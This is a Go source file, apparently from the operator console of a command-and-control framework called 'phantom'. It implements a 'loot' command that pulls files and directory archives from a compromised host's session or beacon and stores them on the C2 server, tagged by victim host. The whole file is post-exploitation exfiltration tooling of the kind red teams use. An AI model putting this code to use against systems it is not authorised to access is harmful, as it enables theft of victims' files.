package loot


import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"fmt"
	"io"
	"path/filepath"
	"strings"

	"github.com/spf13/cobra"
	"google.golang.org/protobuf/proto"

	"github.com/cryptdefender3232/phantom/client/console"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/cryptdefender3232/phantom/util/encoders"
)

func ValidateLootFileType(lootFileTypeInput string, data []byte) clientpb.FileType {
	lootFileType, err := lootFileTypeFromHumanStr(lootFileTypeInput)
	if lootFileType == -1 || err != nil {
		if isText(data) {
			lootFileType = clientpb.FileType_TEXT
		} else {
			lootFileType = clientpb.FileType_BINARY
		}
	}

	return lootFileType
}

func PerformDownload(remotePath string, fileName string, cmd *cobra.Command, con *console.PhantomClient) (*phantompb.Download, error) {
	ctrl := make(chan bool)
	con.SpinUntil(fmt.Sprintf("%s -> %s", fileName, "loot"), ctrl)
	download, err := con.Rpc.Download(context.Background(), &phantompb.DownloadReq{
		Request: con.ActiveTarget.Request(cmd),
		Path:    remotePath,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		return nil, err
	}
	if download.Response != nil && download.Response.Async {
		con.AddBeaconCallback(download.Response.TaskID, func(task *clientpb.BeaconTask) {
			err = proto.Unmarshal(task.Response, download)
			if err != nil {
				con.PrintErrorf("Failed to decode response %s\n", err)
			}
		})
		con.PrintAsyncResponse(download.Response)
	}

	if download.Response != nil && download.Response.Err != "" {
		return nil, fmt.Errorf("%s", download.Response.Err)
	}

	if download.Encoder == "gzip" {
		download.Data, err = new(encoders.Gzip).Decode(download.Data)
		if err != nil {
			return nil, fmt.Errorf("decoding failed %s", err)
		}
	}

	return download, nil
}

func CreateLootMessage(hostUUID string, fileName string, lootName string, lootFileType clientpb.FileType, data []byte) *clientpb.Loot {
	if lootName == "" {
		lootName = fileName
	}
	lootMessage := &clientpb.Loot{
		Name:           lootName,
		OriginHostUUID: hostUUID,
		FileType:       lootFileType,
		File: &commonpb.File{
			Name: fileName,
			Data: data,
		},
	}
	return lootMessage
}

func SendLootMessage(loot *clientpb.Loot, con *console.PhantomClient) {
	control := make(chan bool)
	con.SpinUntil(fmt.Sprintf("Sending looted file (%s) to the server...", loot.Name), control)

	loot, err := con.Rpc.LootAdd(context.Background(), loot)
	control <- true
	<-control
	if err != nil {
		con.PrintErrorf("%s\n", err)
	}

	if loot.Name != loot.File.Name {
		con.PrintInfof("Successfully looted %s (%s) (ID: %s)\n", loot.File.Name, loot.Name, loot.ID)
	} else {
		con.PrintInfof("Successfully looted %s (ID: %s)\n", loot.Name, loot.ID)
	}
}

func LootDownload(download *phantompb.Download, lootName string, fileType clientpb.FileType, cmd *cobra.Command, con *console.PhantomClient) {
	if download.Response != nil && download.Response.Err != "" {
		con.PrintErrorf("%s\n", download.Response.Err)
		return
	}


	if !download.IsDir {
		downloadPath := strings.ReplaceAll(download.Path, "\\", "/")
		lootMessage := CreateLootMessage(con.ActiveTarget.GetHostUUID(), filepath.Base(downloadPath), lootName, fileType, download.Data)
		SendLootMessage(lootMessage, con)
	} else {
		decompressedDownload, err := gzip.NewReader(bytes.NewReader(download.Data))
		if err != nil {
			con.PrintErrorf("Could not decompress downloaded data: %s", err)
			return
		}

		tarReader := tar.NewReader(decompressedDownload)

		for {
			entryHeader, err := tarReader.Next()
			if err == io.EOF {
				break
			}

			if err != nil {
				break
			}

			if entryHeader == nil {
				continue
			}

			if entryHeader.Typeflag == tar.TypeDir {
				continue
			}

			fileData, err := io.ReadAll(tarReader)
			if err == nil {
				lootMessage := CreateLootMessage(con.ActiveTarget.GetHostUUID(), filepath.Base(entryHeader.Name), lootName, fileType, fileData)
				SendLootMessage(lootMessage, con)
			}
		}
	}
}

func LootText(text string, lootName string, lootFileName string, fileType clientpb.FileType, con *console.PhantomClient) {
	lootMessage := CreateLootMessage(con.ActiveTarget.GetHostUUID(), lootFileName, lootName, fileType, []byte(text))
	SendLootMessage(lootMessage, con)
}

func LootBinary(data []byte, lootName string, lootFileName string, fileType clientpb.FileType, con *console.PhantomClient) {
	lootMessage := CreateLootMessage(con.ActiveTarget.GetHostUUID(), lootFileName, lootName, fileType, data)
	SendLootMessage(lootMessage, con)
}

func LootAddRemoteCmd(cmd *cobra.Command, con *console.PhantomClient, args []string) {
	session := con.ActiveTarget.GetSessionInteractive()
	if session == nil {
		return
	}
	remotePath := args[0]
	fileName := filepath.Base(remotePath)
	name, _ := cmd.Flags().GetString("name")

	download, err := PerformDownload(remotePath, fileName, cmd, con)
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	fileType, _ := cmd.Flags().GetString("file-type")
	lootFileType := ValidateLootFileType(fileType, download.Data)
	LootDownload(download, name, lootFileType, cmd, con)
}
